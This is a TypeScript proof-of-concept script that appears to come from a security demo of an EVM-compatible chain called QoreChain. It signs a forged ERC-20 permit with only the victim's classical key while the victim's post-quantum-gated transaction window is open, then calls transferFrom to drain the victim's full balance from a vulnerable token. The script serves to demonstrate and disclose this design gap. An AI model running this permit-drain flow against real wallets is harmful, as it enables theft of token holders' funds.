/**
 * QoreChain v3.2.8 gates in-contract ecrecover on the signer's live EVM window. (We verified it:
 * with V's window closed, the permit drain reverts ECDSAInvalidSignature, see 02.)
 * Residual gap: a window is scoped by time and count, not by intent. While V has a window open
 * (for example to use a dApp), an attacker with ONLY V's classical key can sign a permit and drain V
 * through any contract the window admits. V's PQ key authorised "a window", not this transfer.
 * PQGatedPermit / PQSignedPermit bind consent to the exact digest, so they are not exposed.
 */
import { type Address } from "viem";
import { pub, wallet, victim, attacker, tokenAbi, loadDeployments, signPermit, recordTx, revertReason, fmt, c, step, txLine } from "./lib.ts";
import { actor, windowStatus } from "./qore.ts";

const d = loadDeployments();
const V = victim(), A = attacker();
const w = await windowStatus(actor("VICTIM"));
console.log(c.bold(`V's EVM window: live=${w.live} remainingTxs=${w.remainingTxs} remainingBlocks=${w.remainingBlocks}`));
if (!w.live) { console.log(c.red("open it first: npx tsx demo/setup.ts window-victim")); process.exit(1); }

for (const name of ["VulnerableToken", "GatedToken"] as const) {
  const token = d.contracts[name === "VulnerableToken" ? (d.contracts.VulnerableTokenWindowRace ? "VulnerableTokenWindowRace" : name) : name] as Address;
  const bv = await pub.readContract({ address: token, abi: tokenAbi, functionName: "balanceOf", args: [V.address] });
  step(`${name}: A signs a permit as V (classical key only) while V's window is open`);
  if (bv === 0n) { console.log(c.dim(`  ${token}: V's balance already drained in an earlier run`)); continue; }
  const deadline = BigInt(Math.floor(Date.now() / 1000) + 3600);
  const p = await signPermit(token, A.address, bv, deadline);
  try {
    await pub.simulateContract({ account: A, address: token, abi: tokenAbi, functionName: "permit", args: [p.owner, A.address, bv, deadline, p.v, p.r, p.s] });
  } catch (e) {
    console.log(`  permit refused: ${c.green(revertReason(e))}`);
    const h = await wallet(A).writeContract({ address: token, abi: tokenAbi, functionName: "permit", args: [p.owner, A.address, bv, deadline, p.v, p.r, p.s], gas: 200_000n });
    const rc = await pub.waitForTransactionReceipt({ hash: h });
    txLine(`permit (status=${rc.status})`, h);
    recordTx(`windowRace${name}Revert`, h);
    continue;
  }
  const h1 = await wallet(A).writeContract({ address: token, abi: tokenAbi, functionName: "permit", args: [p.owner, A.address, bv, deadline, p.v, p.r, p.s] });
  await pub.waitForTransactionReceipt({ hash: h1 });
  txLine("permit       ", h1);
  const h2 = await wallet(A).writeContract({ address: token, abi: tokenAbi, functionName: "transferFrom", args: [V.address, A.address, bv] });
  await pub.waitForTransactionReceipt({ hash: h2 });
  txLine("transferFrom ", h2);
  recordTx(`windowRace${name}Permit`, h1);
  recordTx(`windowRace${name}`, h2);
  const after = await pub.readContract({ address: token, abi: tokenAbi, functionName: "balanceOf", args: [V.address] });
  console.log(`  V now ${c.red(fmt(after))}. ${c.red("DRAINED during V's window, without V's PQ key")}`);
}
